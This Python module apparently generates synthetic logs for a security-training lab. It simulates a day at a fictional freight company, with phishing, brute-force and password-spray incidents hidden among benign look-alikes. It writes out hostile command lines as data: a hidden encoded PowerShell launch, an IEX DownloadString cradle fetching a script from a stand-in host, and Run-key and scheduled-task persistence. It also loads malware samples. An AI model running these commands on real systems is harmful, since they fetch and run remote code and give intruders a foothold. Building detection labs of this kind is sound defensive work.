"""The lab scenario: one day at Meridian Freight (all times UTC, office in London).

Three incidents hide in a normal working day:

  INC-A  "QuillBeacon"  phishing -> macro -> PowerShell stager -> implant with HTTP C2 beacon
         -> UAC bypass -> Defender disabled -> LSASS dump -> PsExec lateral movement with a
         stolen admin password -> backdoor domain admin -> RAR staging -> DNS-tunnel exfil
         -> security log cleared.
  INC-B  SSH brute force against WEB-01 -> valid account (deploy) -> PHP webshell.
  INC-C  Entra ID password spray -> one legacy-auth success (a.okafor, no MFA).

Plus benign look-alikes that trip naive detections (SCCM encoded PowerShell, IT admin's
legit PsExec, IT discovery commands, Teams heartbeat "beacon", a web vulnerability scanner).
"""
from __future__ import annotations

from datetime import timedelta

from .. import samples
from .builder import Gen, fake_hashes, real_hashes
from .model import (
    COMPANY,
    EMAIL_DOMAIN,
    HOST_BY_NAME,
    INFRA,
    NETBIOS,
    OFFICE_EGRESS_IP,
    USER_BY_SAM,
    USERS,
    WORKSTATIONS,
    CLOUD_ONLY,
)

I = INFRA  # noqa: E741

BENIGN_SITES = {
    "www.google.com": "142.250.180.4",
    "www.bing.com": "13.107.21.200",
    "github.com": "140.82.121.4",
    "www.maersk.com": "23.45.112.19",
    "www.dhl.com": "23.212.248.85",
    "www.bbc.co.uk": "151.101.0.81",
    "www.linkedin.com": "13.107.42.14",
    "meridianfreight.sharepoint.com": "13.107.136.10",
    "outlook.office365.com": "52.96.88.146",
    "login.microsoftonline.com": "20.190.151.68",
    "teams.microsoft.com": "52.113.194.132",
    "presence.teams.microsoft.com": "52.114.88.29",
    "v10.events.data.microsoft.com": "20.42.65.92",
    "update.googleapis.com": "142.250.180.35",
    "www.gov.uk": "151.101.64.144",
}
HTTP_SITES = {
    "ctldl.windowsupdate.com": "93.184.221.240",
    "ocsp.digicert.com": "72.21.91.29",
}
INTERNAL_NAMES = {
    "dc01.meridian.local": "10.10.10.10",
    "srv-file-01.meridian.local": "10.10.10.20",
    "meridian.local": "10.10.10.10",
}
DOCS = ["Q3_Freight_Costs", "Invoice_Tracker", "Budget_2027", "Carrier_Rates", "Payroll_Summary",
        "Customs_Declarations", "Fleet_Maintenance", "Vendor_List", "Quarterly_Report", "Route_Planning"]
BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
]
CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
EDGE = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
OFFICE = r"C:\Program Files\Microsoft Office\root\Office16"
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
TEAMS = r"C:\Program Files\WindowsApps\MSTeams_24335.208.3315.1951_x64__8wekyb3d8ekwe\ms-teams.exe"
SSH_SERVER_BANNER = b"SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10\r\n"
CCM_SCRIPT = "Get-CimInstance Win32_OperatingSystem | Select-Object LastBootUpTime, FreePhysicalMemory | ConvertTo-Json"


def build(g: Gen) -> None:
    import base64

    g.facts["company"] = COMPANY
    g.facts["window_start_utc"] = g.base.isoformat()
    g.facts["window_end_utc"] = (g.base + timedelta(days=1)).isoformat()
    ccm_enc = base64.b64encode(CCM_SCRIPT.encode("utf-16-le")).decode()
    background_endpoints(g, ccm_enc)
    background_linux_and_web(g)
    background_email_and_cloud(g)
    inc_a_quillbeacon(g)
    inc_b_web01(g)
    inc_c_spray(g)
    g.events.sort(key=lambda e: e["ts"])
    g.flows.sort(key=lambda f: f.ts)


# =============================================================================== background
def browse(g: Gen, ts, proc, host, site=None, sysmon_net=False):
    site = site or g.rng.choice(list(BENIGN_SITES))
    ip = BENIGN_SITES[site]
    g.dns(ts, proc, host, site, [ip], sysmon=g.rng.random() < 0.5)
    g.tls(ts + timedelta(seconds=0.05), proc, host, ip, site, up=g.rng.randint(300, 1800),
          down=g.rng.randint(2000, 60000), sysmon=sysmon_net)


def background_endpoints(g: Gen, ccm_enc: str) -> None:
    rng = g.rng
    # --- workstation users' day
    for h in WORKSTATIONS:
        sam = h.owner
        start = g.T(7, rng.randint(40, 59), rng.uniform(0, 59)) if rng.random() < 0.5 else g.T(8, rng.randint(0, 50))
        end = g.T(17, rng.randint(0, 59)) if sam != "m.reyes" else g.T(18, 40)
        g.logon(start, h.name, sam, 2, src_ip="127.0.0.1", workstation=h.name, package="Negotiate",
                process=r"C:\Windows\System32\svchost.exe")
        g.logon(start + timedelta(seconds=0.3), "DC01", sam, 3, src_ip=h.ip, workstation="-", package="Kerberos")
        g.tcp_blob(start, None, h.name, "10.10.10.10", 88, 1500, 1600, sysmon=False)
        g.tcp_blob(start + timedelta(seconds=0.2), None, h.name, "10.10.10.10", 389, 900, 4200, sysmon=False)
        explorer = g.user_session(h.name, sam, start + timedelta(seconds=2))
        t0 = start + timedelta(seconds=20)
        onedrive = g.spawn(t0, h.name, rf"C:\Users\{sam}\AppData\Local\Microsoft\OneDrive\OneDrive.exe",
                           rf'"C:\Users\{sam}\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background', explorer,
                           cwd=rf"C:\Users\{sam}" + "\\")
        sid = USER_BY_SAM[sam].sid
        od_path = rf"C:\Users\{sam}\AppData\Local\Microsoft\OneDrive\OneDrive.exe"
        # benign Run key that points into AppData: the classic false positive for Run-key detections
        g.reg_set(t0 + timedelta(seconds=2), onedrive, rf"HKU\{sid}\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\OneDrive",
                  f'"{od_path}" /background')
        teams = g.spawn(t0 + timedelta(seconds=4), h.name, TEAMS, f'"{TEAMS}" --system-initiated', explorer)
        g.file_create(t0 + timedelta(seconds=6), teams,
                      rf"C:\Users\{sam}\AppData\Local\Packages\MSTeams_8wekyb3d8ekwe\LocalCache\Microsoft\MSTeams\Logs\MSTeams_{g.base:%Y-%m-%d}.log")
        outlook = g.spawn(t0 + timedelta(seconds=30), h.name, rf"{OFFICE}\OUTLOOK.EXE", rf'"{OFFICE}\OUTLOOK.EXE" ',
                          explorer, cwd=rf"C:\Users\{sam}" + "\\")
        g.sysprocs[h.name][f"outlook:{sam}"] = outlook
        browse(g, t0 + timedelta(seconds=5), onedrive, h.name, "meridianfreight.sharepoint.com", sysmon_net=True)
        browse(g, t0 + timedelta(seconds=31), outlook, h.name, "outlook.office365.com", sysmon_net=True)

        # Teams presence heartbeat: a very regular *benign* beacon (RITA will score it)
        t = t0 + timedelta(seconds=8)
        g.dns(t, teams, h.name, "presence.teams.microsoft.com", [BENIGN_SITES["presence.teams.microsoft.com"]])
        while t < end:
            g.tls(t, teams, h.name, BENIGN_SITES["presence.teams.microsoft.com"], "presence.teams.microsoft.com",
                  up=rng.randint(380, 420), down=rng.randint(900, 1100), sysmon=False)
            t += timedelta(seconds=300 * rng.uniform(0.97, 1.03))
        # Outlook sync
        t = t0 + timedelta(minutes=2)
        while t < end:
            g.tls(t, outlook, h.name, BENIGN_SITES["outlook.office365.com"], "outlook.office365.com",
                  up=rng.randint(500, 3000), down=rng.randint(2000, 90000), sysmon=False)
            t += timedelta(minutes=rng.uniform(6, 15))

        browser = CHROME if rng.random() < 0.6 else EDGE
        bproc = g.spawn(t0 + timedelta(minutes=rng.randint(1, 9)), h.name, browser, f'"{browser}"', explorer)
        t = t0 + timedelta(minutes=10)
        while t < end:
            if g.T(12, 5) < t < g.T(12, 50) and rng.random() < 0.7:
                t += timedelta(minutes=rng.uniform(5, 15))
                continue
            r = rng.random()
            if r < 0.45:
                browse(g, t, bproc, h.name, sysmon_net=rng.random() < 0.15)
                if rng.random() < 0.12:
                    fn = rng.choice(["INV-{}.pdf", "rate_card_{}.pdf", "manifest_{}.csv", "Shipment_{}.docx"]).format(
                        rng.randint(10000, 99999))
                    g.file_create(t + timedelta(seconds=8), bproc, rf"C:\Users\{sam}\Downloads\{fn}")
                    g.file_create(t + timedelta(seconds=8.1), bproc, rf"C:\Users\{sam}\Downloads\{fn}:Zone.Identifier")
            elif r < 0.62:
                doc = rng.choice(DOCS)
                app, ext = rng.choice([("EXCEL.EXE", "xlsx"), ("WINWORD.EXE", "docx")])
                p = g.spawn(t, h.name, rf"{OFFICE}\{app}", rf'"{OFFICE}\{app}" "C:\Users\{sam}\Documents\{doc}.{ext}"',
                            explorer, cwd=rf"C:\Users\{sam}\Documents" + "\\")
                g.file_create(t + timedelta(seconds=2), p, rf"C:\Users\{sam}\Documents\~${doc}.{ext}")
                g.reg_set(t + timedelta(seconds=1), explorer,
                          rf"HKU\{sid}\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs\.{ext}\MRUListEx",
                          "Binary Data")
                if rng.random() < 0.3:
                    g.spawn(t + timedelta(seconds=rng.uniform(30, 300)), h.name, r"C:\Windows\splwow64.exe",
                            r"C:\Windows\splwow64.exe 12288", p)
            elif r < 0.72:
                g.spawn(t, h.name, r"C:\Windows\System32\notepad.exe",
                        rf'"C:\Windows\system32\notepad.exe" C:\Users\{sam}\Desktop\notes.txt', explorer)
            elif r < 0.82:
                g.spawn(t, h.name, r"C:\Windows\System32\RuntimeBroker.exe",
                        r"C:\Windows\System32\RuntimeBroker.exe -Embedding", g.sysprocs[h.name]["svchost_dcom"])
            elif r < 0.9:
                g.logon(t, "SRV-FILE-01", sam, 3, src_ip=h.ip, workstation="-", package="Kerberos")
                g.win(t, "SRV-FILE-01", "Security", 5140, SubjectUserName=sam, SubjectDomainName=NETBIOS,
                      ObjectType="File", IpAddress=h.ip, IpPort=str(rng.randint(49152, 65000)),
                      ShareName=r"\\*\Finance" if USER_BY_SAM[sam].department == "Finance" else r"\\*\Shared",
                      ShareLocalPath=r"\??\D:\Shares\Finance" if USER_BY_SAM[sam].department == "Finance" else r"\??\D:\Shares\Shared",
                      AccessMask="0x1")
                g.dns(t, None, h.name, "srv-file-01.meridian.local", ["10.10.10.20"], sysmon=False)
                g.tcp_blob(t, None, h.name, "10.10.10.20", 445, rng.randint(2000, 40000),
                           rng.randint(10000, 900000), rounds=rng.randint(2, 6), sysmon=False)
            else:
                g.spawn(t, h.name, r"C:\Windows\System32\backgroundTaskHost.exe",
                        r'"C:\Windows\system32\backgroundTaskHost.exe" -ServerName:BackgroundTaskHost.WebAccountProvider',
                        g.sysprocs[h.name]["svchost_dcom"])
            t += timedelta(minutes=rng.uniform(3, 9))

        # a few typo'd passwords during the day
        if rng.random() < 0.6:
            tf = start + timedelta(minutes=rng.randint(60, 400))
            g.logon(tf, h.name, sam, 7, src_ip="127.0.0.1", workstation=h.name, ok=False, package="Negotiate")
            g.logon(tf + timedelta(seconds=9), h.name, sam, 7, src_ip="127.0.0.1", workstation=h.name,
                    package="Negotiate")

    # --- every workstation, around the clock: SCCM client health check (encoded PowerShell, benign!)
    for h in WORKSTATIONS:
        for hour in range(24):
            t = g.T(hour, 15, g.rng.uniform(0, 50))
            ccm_ps = g.spawn(t, h.name, PS, f"{PS} -NoLogo -NoProfile -NonInteractive -EncodedCommand {ccm_enc}",
                             g.sysprocs[h.name]["ccmexec"], cwd=r"C:\Windows\CCM" + "\\")
            g.file_create(t + timedelta(seconds=0.8), ccm_ps,
                          rf"C:\Windows\CCM\SystemTemp\__PSScriptPolicyTest_{g.rng.getrandbits(40):010x}.ps1")
        for hour in (3, 11, 19):
            t = g.T(hour, g.rng.randint(0, 59))
            site = g.rng.choice(list(HTTP_SITES))
            svc = g.sysprocs[h.name]["svchost"]
            g.dns(t, svc, h.name, site, [HTTP_SITES[site]])
            g.http(t + timedelta(seconds=0.05), svc, h.name, HTTP_SITES[site], site, "GET",
                   "/msdownload/update/v3/static/trustedr/en/disallowedcertstl.cab" if "windowsupdate" in site
                   else "/MFEwTzBNMEswSTAJBgUrDgMCGgUABBTfqhLjKLEJQZPin0KCzkdAQpVYowQUsT7DaQP4v0cB1JgmGggC72NkK8MCEAx5qUSwjBGVIJJhX%2BJrHYM%3D",
                   ua="Microsoft-CryptoAPI/10.0", resp_body=g.rng.randbytes(g.rng.randint(400, 6000)),
                   content_type="application/vnd.ms-cab-compressed", sysmon=True)
            g.tls(t + timedelta(seconds=40), svc, h.name, BENIGN_SITES["v10.events.data.microsoft.com"],
                  "v10.events.data.microsoft.com", sysmon=False)

    # --- servers
    for name in ("DC01", "SRV-FILE-01"):
        sp = g.sysprocs[name]
        for hour in range(24):
            t = g.T(hour, g.rng.randint(0, 59))
            g.spawn(t, name, r"C:\Windows\System32\taskhostw.exe", "taskhostw.exe", sp["svchost"])
            if hour % 4 == 0:
                g.spawn(t + timedelta(minutes=2), name, r"C:\Windows\System32\gpupdate.exe",
                        r"gpupdate.exe /target:computer", sp["svchost"])
        if name == "SRV-FILE-01":
            t = g.T(1, 0, 5)
            g.spawn(t, name, r"C:\Windows\System32\wbengine.exe", r'"C:\Windows\system32\wbengine.exe"', sp["services"])
    # computer-account logons on the DC (Kerberos), hourly from every Windows box
    for h in WORKSTATIONS + [HOST_BY_NAME["SRV-FILE-01"]]:
        for hour in range(0, 24, 2):
            t = g.T(hour, g.rng.randint(0, 59), g.rng.uniform(0, 59))
            g.logon(t, "DC01", f"{h.name}$", 3, src_ip=h.ip, workstation="-", package="Kerberos")
            g.tcp_blob(t, None, h.name, "10.10.10.10", 88, 1400, 1500, sysmon=False)
            g.dns(t - timedelta(seconds=0.1), None, h.name, "dc01.meridian.local", ["10.10.10.10"], sysmon=False)

    # --- IT admin (m.reyes) legit activity that looks like attacker tradecraft
    it = HOST_BY_NAME["WS-IT-01"]
    exp = g.sysprocs["WS-IT-01"]["explorer:m.reyes"]
    t = g.T(9, 14, 3)
    cmd = g.spawn(t, it.name, CMD, rf'"{CMD}" ', exp, cwd=r"C:\Users\m.reyes" + "\\")
    g.spawn(t + timedelta(seconds=6), it.name, r"C:\Windows\System32\whoami.exe", "whoami  /groups", cmd)
    g.spawn(t + timedelta(seconds=19), it.name, r"C:\Windows\System32\ipconfig.exe", "ipconfig  /all", cmd)
    g.spawn(t + timedelta(seconds=41), it.name, r"C:\Windows\System32\nltest.exe", "nltest  /dsgetdc:meridian.local", cmd)
    t = g.T(9, 31, 0)
    g.spawn(t, it.name, PS, f'"{PS}" -ExecutionPolicy Bypass -File C:\\IT\\Scripts\\Get-Inventory.ps1', exp,
            cwd=r"C:\IT\Scripts" + "\\")
    # legit PsExec to push a GPO refresh on a sales laptop
    t = g.T(15, 20, 11)
    pse = g.spawn(t, it.name, r"C:\Tools\SysinternalsSuite\PsExec.exe",
                  r"C:\Tools\SysinternalsSuite\PsExec.exe \\WS-SALES-11 -s cmd /c gpupdate /force", cmd,
                  hashes=fake_hashes("psexec.exe"))
    remote_service(g, t, "WS-SALES-11", "m.reyes", it, pse, "cmd /c gpupdate /force", mal=False)
    # m.reyes logs in to WEB-01 over SSH (key) from his workstation
    ssh = g.spawn(g.T(9, 5, 2), it.name, r"C:\Windows\System32\OpenSSH\ssh.exe", "ssh.exe  mreyes@10.10.30.5", cmd)
    g.tcp_blob(g.T(9, 5, 2), ssh, it.name, "10.10.30.5", 22, 18000, 52000, banner_c=b"SSH-2.0-OpenSSH_for_Windows_9.5\r\n",
               banner_s=SSH_SERVER_BANNER, rounds=6)


def remote_service(g: Gen, t, target: str, sam: str, src_host, src_proc, command: str, mal: bool,
                   service="PSEXESVC", step=None, password_in_cmd=False):
    """PsExec-style remote execution: SMB to ADMIN$, service install, child process as SYSTEM."""
    tech_lm, tech_svc = ("T1021.002", "T1569.002") if mal else (None, None)
    tgt = HOST_BY_NAME[target]
    sp = g.sysprocs[target]
    g.tcp_blob(t, src_proc, src_host.name, tgt.ip, 445, 412000, 9000, rounds=8, mal=mal, step=step, tech=tech_lm)
    g.logon(t + timedelta(seconds=0.4), target, sam, 3, src_ip=src_host.ip, workstation=src_host.name,
            package="NTLM", elevated=True, mal=mal, step=step, tech=tech_lm)
    g.win(t + timedelta(seconds=0.5), target, "Security", 5140, mal, step, tech_lm, SubjectUserName=sam,
          SubjectDomainName=NETBIOS, ObjectType="File", IpAddress=src_host.ip, IpPort=str(g.rng.randint(49152, 65000)),
          ShareName=r"\\*\ADMIN$", ShareLocalPath=r"\??\C:\Windows", AccessMask="0x1")
    g.file_create(t + timedelta(seconds=0.9), sp["system"], rf"C:\Windows\{service}.exe",
                  hashes=fake_hashes("psexesvc.exe"), mal=mal, step=step, tech=tech_svc)
    g.win(t + timedelta(seconds=1.2), target, "System", 7045, mal, step, tech_svc, ServiceName=service,
          ImagePath=rf"%SystemRoot%\{service}.exe", ServiceType="user mode service", StartType="demand start",
          AccountName="LocalSystem")
    svc = g.spawn(t + timedelta(seconds=1.4), target, rf"C:\Windows\{service}.exe", rf"C:\Windows\{service}.exe",
                  sp["services"], user=r"NT AUTHORITY\SYSTEM", integrity="System", hashes=fake_hashes("psexesvc.exe"),
                  mal=mal, step=step, tech=tech_svc)
    exe = command.split()[0]
    image = CMD if exe.lower().startswith("cmd") else exe
    child = g.spawn(t + timedelta(seconds=1.9), target, image, command, svc, mal=mal, step=step, tech=tech_svc)
    return svc, child


def background_linux_and_web(g: Gen) -> None:
    rng = g.rng
    web = HOST_BY_NAME["WEB-01"]
    pid = 41000
    # cron
    for hour in range(24):
        for minute in (17,):
            pid += rng.randint(5, 60)
            t = g.T(hour, minute, 1)
            g.syslog(t, "WEB-01", "CRON", pid, "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")
            g.syslog(t + timedelta(seconds=1), "WEB-01", "CRON", pid, "pam_unix(cron:session): session closed for user root")
    # internet background SSH noise (random scanners, never succeed)
    for _ in range(6):
        ip = f"{rng.choice([45, 61, 103, 112, 141, 167, 185, 193])}.{rng.randint(1, 254)}.{rng.randint(1, 254)}.{rng.randint(1, 254)}"
        t = g.T(rng.randint(0, 23), rng.randint(0, 59))
        for _ in range(rng.randint(2, 7)):
            user = rng.choice(["root", "admin", "test", "user", "oracle", "postgres"])
            ssh_attempt(g, t, ip, user, ok=False, pid=rng.randint(30000, 60000))
            t += timedelta(seconds=rng.uniform(2, 9))
    # admin's legit SSH session (key auth) at 09:05
    t = g.T(9, 5, 3)
    p = 52311
    g.syslog(t, "WEB-01", "sshd", p, "Accepted publickey for mreyes from 10.10.20.11 port 51022 ssh2: ED25519 SHA256:7qkV8m1nGdAq0dCjS0q0xF4mE2b9tq7cHk3LmPzY2wQ")
    g.syslog(t, "WEB-01", "sshd", p, "pam_unix(sshd:session): session opened for user mreyes(uid=1000) by (uid=0)")
    g.syslog(t + timedelta(seconds=40), "WEB-01", "sudo", 0,
             "  mreyes : TTY=pts/0 ; PWD=/home/mreyes ; USER=root ; COMMAND=/usr/bin/apt-get upgrade -y nginx")
    g.syslog(t + timedelta(minutes=9), "WEB-01", "sshd", p, "pam_unix(sshd:session): session closed for user mreyes")

    # web visitors
    pool = [f"{rng.choice([81, 86, 92, 109, 151, 176, 212])}.{rng.randint(1, 254)}.{rng.randint(1, 254)}.{rng.randint(1, 254)}"
            for _ in range(160)]
    pages = [("/", 200, 5120), ("/track.php?id=MF{}", 200, 3800), ("/css/site.css", 200, 14200), ("/js/app.js", 200, 48100),
             ("/img/logo.png", 200, 9120), ("/contact", 200, 4100), ("/careers", 200, 6900), ("/favicon.ico", 200, 1150),
             ("/robots.txt", 200, 68), ("/old-quote-form", 404, 162)]
    for hour in range(24):
        n = rng.randint(4, 9) if 7 <= hour <= 19 else rng.randint(0, 3)
        for _ in range(n):
            t = g.T(hour, rng.randint(0, 59), rng.uniform(0, 59))
            ip, ua = rng.choice(pool), rng.choice(BROWSER_UAS)
            for path, status, size in rng.sample(pages, rng.randint(1, 4)):
                uri = path.format(rng.randint(100000, 999999)) if "{}" in path else path
                web_request(g, t, ip, "GET", uri, status, size + rng.randint(-50, 50), ua)
                t += timedelta(seconds=rng.uniform(0.1, 4))
    _ = web


def ssh_attempt(g: Gen, t, ip, user, ok, pid, mal=False, step=None, tech=None, invalid=None):
    port = g.rng.randint(32768, 60999)
    invalid = invalid if invalid is not None else user not in ("root", "deploy", "mreyes", "ubuntu")
    if invalid:
        g.syslog(t, "WEB-01", "sshd", pid, f"Invalid user {user} from {ip} port {port}", mal=mal, step=step, tech=tech)
    if ok:
        g.syslog(t + timedelta(seconds=1.1), "WEB-01", "sshd", pid, f"Accepted password for {user} from {ip} port {port} ssh2",
                 mal=mal, step=step, tech=tech)
        g.syslog(t + timedelta(seconds=1.2), "WEB-01", "sshd", pid,
                 f"pam_unix(sshd:session): session opened for user {user}(uid=1001) by (uid=0)", mal=mal, step=step, tech=tech)
    else:
        prefix = "invalid user " if invalid else ""
        g.syslog(t + timedelta(seconds=1.6), "WEB-01", "sshd", pid,
                 f"Failed password for {prefix}{user} from {ip} port {port} ssh2", mal=mal, step=step, tech=tech)
        g.syslog(t + timedelta(seconds=1.7), "WEB-01", "sshd", pid,
                 f"Connection closed by {'invalid user ' if invalid else 'authenticating user '}{user} {ip} port {port} [preauth]",
                 mal=mal, step=step, tech=tech)
    if not ok:  # successful logins get a long interactive session flow from the caller
        g.tcp_blob(t, None, "WEB-01", "10.10.30.5", 22, 1700, 2100,
                   banner_c=b"SSH-2.0-libssh_0.9.6\r\n" if mal else b"SSH-2.0-Go\r\n", banner_s=SSH_SERVER_BANNER,
                   rounds=3, sysmon=False, src_ip=ip, sport=port)
    return port


def web_request(g: Gen, t, ip, method, uri, status, size, ua, mal=False, step=None, tech=None, body=None,
                referer="-"):
    g.weblog(t, ip, method, uri, status, size, ua, referer=referer, mal=mal, step=step, tech=tech)
    resp = body if body is not None else (b"<!DOCTYPE html><html><head><title>Meridian Freight</title></head><body>"
                                          + b"x" * max(0, size - 90) + b"</body></html>")
    g.http(t, None, "WEB-01", "10.10.30.5", "www.meridianfreight.com", method, uri, ua=ua, status=status,
           resp_body=resp, src_ip=ip, sysmon=False, mal=mal, step=step, tech=tech, server_hdr="nginx/1.18.0 (Ubuntu)")


def background_email_and_cloud(g: Gen) -> None:
    rng = g.rng
    partners = ["ops@maersk-partner.com", "invoices@dhl-billing.com", "noreply@sharepointonline.com",
                "billing@fleetfuel.co.uk", "hr@meridianfreight.com", "it-support@meridianfreight.com",
                "news@lloydslist.com", "customs@hmrc-updates.gov.uk"]
    subjects = ["Invoice {n} attached", "Weekly freight summary", "Re: Route change for shipment MF{n}",
                "Your SharePoint digest", "Fuel card statement", "IT maintenance window Saturday",
                "Customs declaration {n} accepted", "Lunch & learn: new TMS features"]
    for u in USERS:
        for _ in range(rng.randint(8, 18)):
            t = g.T(rng.randint(6, 18), rng.randint(0, 59), rng.uniform(0, 59))
            s = rng.choice(partners)
            subj = rng.choice(subjects).format(n=rng.randint(10000, 99999))
            att = [{"FileName": f"INV-{rng.randint(10000, 99999)}.pdf", "FileType": "pdf",
                    "SHA256": fake_hashes("inv", str(rng.random()))["SHA256"].lower()}] if "Invoice" in subj else []
            g.email(t, s, u.upn, subj, attachments=att, sender_ip=f"40.107.{rng.randint(1, 250)}.{rng.randint(1, 250)}")
    # normal Entra ID sign-ins
    home_ips = {u.sam: f"{rng.choice([81, 86, 92, 109])}.{rng.randint(1, 254)}.{rng.randint(1, 254)}.{rng.randint(1, 254)}"
                for u in USERS}
    for u in USERS:
        for _ in range(rng.randint(3, 7)):
            t = g.T(rng.randint(7, 18), rng.randint(0, 59), rng.uniform(0, 59))
            office = rng.random() < 0.8
            g.signin(t, u.upn, OFFICE_EGRESS_IP if office else home_ips[u.sam],
                     app=rng.choice(["Microsoft Teams", "Office 365 Exchange Online", "Office 365 SharePoint Online",
                                     "Microsoft Office"] + (["Azure Portal"] if u.admin else [])),
                     client="Browser" if rng.random() < 0.5 else "Mobile Apps and Desktop clients",
                     country="GB", city="London" if office else rng.choice(["Reading", "Croydon", "Watford"]),
                     mfa=not office or rng.random() < 0.3)
        if rng.random() < 0.3:
            t = g.T(rng.randint(8, 17), rng.randint(0, 59))
            g.signin(t, u.upn, OFFICE_EGRESS_IP, result="50126", desc="Invalid username or password or Invalid on-premise username or password.",
                     country="GB", city="London", mfa=False)


# =============================================================================== INC-A
def inc_a_quillbeacon(g: Gen) -> None:
    rng = g.rng
    ws = HOST_BY_NAME["WS-FIN-07"]
    fs = HOST_BY_NAME["SRV-FILE-01"]
    it = HOST_BY_NAME["WS-IT-01"]
    jh = USER_BY_SAM["j.harlow"]
    xlsm, implant_bytes, stager = (samples.load(I.phish_attachment), samples.load("msteamsupd.exe"),
                                   samples.load("a.ps1"))
    xlsm_h, implant_h = real_hashes(xlsm), real_hashes(implant_bytes)
    enc = samples.encoded_command()

    # 08:47 IT admin RDPs to the finance workstation to fix a printer -> his credentials sit in LSASS
    t = g.T(8, 47, 5)
    mst = g.spawn(t - timedelta(seconds=3), it.name, r"C:\Windows\System32\mstsc.exe", r'"C:\Windows\system32\mstsc.exe" /v:WS-FIN-07',
                  g.sysprocs["WS-IT-01"]["explorer:m.reyes"])
    g.tcp_blob(t - timedelta(seconds=2), mst, it.name, ws.ip, 3389, 380000, 2900000, rounds=12)
    g.logon(t, ws.name, "m.reyes", 10, src_ip=it.ip, workstation="WS-IT-01", package="Negotiate", elevated=True,
            step="A00-admin-rdp")
    g.facts["admin_rdp_to_patient_zero"] = {"user": "m.reyes", "from": "WS-IT-01", "time": t.isoformat(), "logon_type": 10}

    # 09:12 phishing email to five finance users
    t = g.T(9, 12, 7)
    att = {"FileName": I.phish_attachment, "FileType": "xlsm", "SHA256": xlsm_h["SHA256"].lower()}
    recips = ["j.harlow", "p.nakamura", "d.whitfield", "s.ibrahim", "l.moreau"]
    mid = g.guid().strip("{}").lower()
    for i, sam in enumerate(recips):
        g.email(t + timedelta(seconds=i * 0.8), I.phish_sender, USER_BY_SAM[sam].upn, I.phish_subject, attachments=[att],
                delivery="Delivered" if sam != "l.moreau" else "Delivered", location="Inbox" if sam != "l.moreau" else "Junk folder",
                sender_ip=I.phish_sender_ip, mal=True, step="A01-phish", tech="T1566.001", msg_id=mid)
    g.facts["phish"] = {"sender": I.phish_sender, "sender_ip": I.phish_sender_ip, "subject": I.phish_subject,
                        "attachment": I.phish_attachment, "attachment_sha256": xlsm_h["SHA256"].lower(),
                        "recipients": [USER_BY_SAM[s].upn for s in recips], "inbox_recipients": 4, "time": t.isoformat()}

    # 09:31 j.harlow opens the attachment from Outlook
    outlook = g.sysprocs[ws.name]["outlook:j.harlow"]
    t = g.T(9, 31, 18)
    cache = rf"C:\Users\j.harlow\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\8XK2QJ4M\{I.phish_attachment}"
    g.file_create(t, outlook, cache, hashes=xlsm_h, mal=True, step="A02-open", tech="T1204.002")
    excel = g.spawn(t + timedelta(seconds=4), ws.name, rf"{OFFICE}\EXCEL.EXE", rf'"{OFFICE}\EXCEL.EXE" "{cache}"', outlook,
                    mal=True, step="A02-open", tech="T1204.002", cwd=r"C:\Users\j.harlow\Documents" + "\\")
    t = g.T(9, 31, 40)
    cmd = g.spawn(t, ws.name, CMD, f"{CMD} /c powershell -nop -w hidden -enc {enc}", excel, mal=True, step="A03-macro",
                  tech="T1059.003")
    ps = g.spawn(t + timedelta(seconds=0.6), ws.name, PS, f"powershell  -nop -w hidden -enc {enc}", cmd, mal=True,
                 step="A03-macro", tech="T1059.001")
    g.facts["initial_execution"] = {"host": ws.name, "user": "j.harlow", "time": excel["start"].isoformat() if isinstance(excel, dict) else excel.start.isoformat(),
                                    "chain": "OUTLOOK.EXE > EXCEL.EXE > cmd.exe > powershell.exe",
                                    "encoded_command_decoded": "IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')"}
    # stager download (no User-Agent: .NET WebClient default)
    t = g.T(9, 31, 43)
    g.dns(t, ps, ws.name, I.stager_domain, [I.stager_ip], ttl=60, mal=True, step="A04-stager", tech="T1105")
    g.http(t + timedelta(seconds=0.2), ps, ws.name, I.stager_ip, I.stager_domain, "GET", I.stager_uri, ua=None,
           resp_body=stager, content_type="text/plain", gzip_body=True, mal=True, step="A04-stager", tech="T1105",
           server_hdr="Apache")
    t = g.T(9, 31, 46)
    g.http(t, ps, ws.name, I.stager_ip, I.stager_domain, "GET", I.payload_uri, ua=None, resp_body=implant_bytes,
           content_type="application/octet-stream", gzip_body=True, mal=True, step="A04-stager", tech="T1105",
           server_hdr="Apache")
    g.file_create(t + timedelta(seconds=1.5), ps, I.implant_path, hashes=implant_h, mal=True, step="A04-stager", tech="T1105")
    run_key = rf"HKU\{jh.sid}\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\{I.run_key_name}"
    g.reg_set(g.T(9, 31, 52), ps, run_key, I.implant_path, mal=True, step="A05-persist", tech="T1547.001")
    st = g.spawn(g.T(9, 31, 55), ws.name, r"C:\Windows\System32\schtasks.exe",
                 f'"C:\\Windows\\system32\\schtasks.exe" /create /tn "{I.task_name}" /tr {I.implant_path} /sc onlogon /rl limited /f',
                 ps, mal=True, step="A05-persist", tech="T1053.005")
